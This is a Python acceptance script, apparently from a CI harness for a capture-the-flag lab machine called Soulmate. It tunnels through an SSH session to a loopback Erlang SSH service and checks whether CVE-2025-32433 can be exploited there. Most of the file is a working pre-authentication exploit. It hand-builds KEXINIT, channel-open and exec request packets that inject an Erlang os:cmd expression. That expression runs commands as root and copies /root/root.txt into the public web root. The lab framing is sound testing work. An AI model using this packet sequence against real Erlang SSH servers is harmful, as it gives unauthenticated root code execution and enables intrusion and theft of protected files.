#!/usr/bin/env python3
"""Local-only acceptance for CVE-2025-32433 on the Soulmate Erlang SSH service.

The helper tunnels to the target's loopback-only Erlang SSH listener through the
already-authenticated ben OpenSSH session, then sends the pre-auth protocol
message sequence. The fixed command writes only identity and Root-Flag proof
files into this disposable CI target's public document root.
"""
from __future__ import annotations

import struct
import time

import requests

SITE_HOST = "soulmate.trytopwn.test"
SSH_BANNER = b"SSH-2.0-OpenSSH_8.9\r\n"
IDENTITY_PATH = "/ci-root-identity.txt"
ROOT_FLAG_PATH = "/ci-root-flag.txt"


def _ssh_string(value: str) -> bytes:
    encoded = value.encode("utf-8")
    return struct.pack(">I", len(encoded)) + encoded


def _packet(payload: bytes, block_size: int = 8) -> bytes:
    padding = block_size - ((len(payload) + 5) % block_size)
    if padding < 4:
        padding += block_size
    return (
        struct.pack(">I", len(payload) + 1 + padding)
        + bytes([padding])
        + payload
        + bytes(padding)
    )


def _kexinit() -> bytes:
    name_list = lambda values: _ssh_string(",".join(values))
    payload = (
        b"\x14"
        + bytes(16)
        + name_list([
            "curve25519-sha256",
            "ecdh-sha2-nistp256",
            "diffie-hellman-group-exchange-sha256",
            "diffie-hellman-group14-sha256",
        ])
        + name_list(["rsa-sha2-256", "rsa-sha2-512"])
        + name_list(["aes128-ctr"]) * 2
        + name_list(["hmac-sha1"]) * 2
        + name_list(["none"]) * 2
        + name_list([]) * 2
        + b"\x00"
        + struct.pack(">I", 0)
    )
    return _packet(payload)


def _channel_open() -> bytes:
    payload = (
        b"\x5a"
        + _ssh_string("session")
        + struct.pack(">I", 0)
        + struct.pack(">I", 0x68000)
        + struct.pack(">I", 0x10000)
    )
    return _packet(payload)


def _channel_request(command: str) -> bytes:
    erl_expression = f'os:cmd("{command}").'
    payload = (
        b"\x62"
        + struct.pack(">I", 0)
        + _ssh_string("exec")
        + b"\x01"
        + _ssh_string(erl_expression)
    )
    return _packet(payload)


def _check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)
    print("[PASS] " + message, flush=True)


def verify(outer_ssh, base_url: str, expected_root_flag: str) -> None:
    transport = outer_ssh.get_transport()
    if transport is None or not transport.is_active():
        raise RuntimeError("The ben OpenSSH transport is not active")

    # The destination is deliberately fixed to the machine's loopback-only
    # Erlang SSH service; no arbitrary host or port can be supplied.
    channel = transport.open_channel(
        "direct-tcpip",
        ("127.0.0.1", 2222),
        ("127.0.0.1", 0),
        timeout=10,
    )
    try:
        channel.settimeout(3)
        channel.sendall(SSH_BANNER)
        banner = channel.recv(1024)
        _check(
            b"SSH-2.0-Erlang/5.2.9" in banner,
            "the forwarded loopback service identifies the vulnerable Erlang SSH 5.2.9 server",
        )

        channel.sendall(_kexinit())
        time.sleep(0.5)
        channel.sendall(_channel_open())
        time.sleep(0.5)

        command = (
            "id > /var/www/soulmate.htb/public/ci-root-identity.txt; "
            "cat /root/root.txt > /var/www/soulmate.htb/public/ci-root-flag.txt"
        )
        channel.sendall(_channel_request(command))
        time.sleep(0.5)
    finally:
        channel.close()

    session = requests.Session()
    session.trust_env = False
    headers = {"Host": SITE_HOST}
    base = base_url.rstrip("/")
    identity = None
    root_flag = None
    deadline = time.monotonic() + 12
    while time.monotonic() < deadline:
        identity_response = session.get(
            base + IDENTITY_PATH, headers=headers, timeout=5
        )
        root_response = session.get(
            base + ROOT_FLAG_PATH, headers=headers, timeout=5
        )
        if identity_response.status_code == 200 and root_response.status_code == 200:
            identity = identity_response.text
            root_flag = root_response.text.strip()
            break
        time.sleep(0.2)

    _check(
        identity is not None and "uid=0(root)" in identity,
        "CVE-2025-32433 executes the fixed identity proof as root before Erlang SSH authentication",
    )
    _check(
        root_flag == expected_root_flag,
        "the unauthenticated Erlang SSH path reads the real Root Flag",
    )
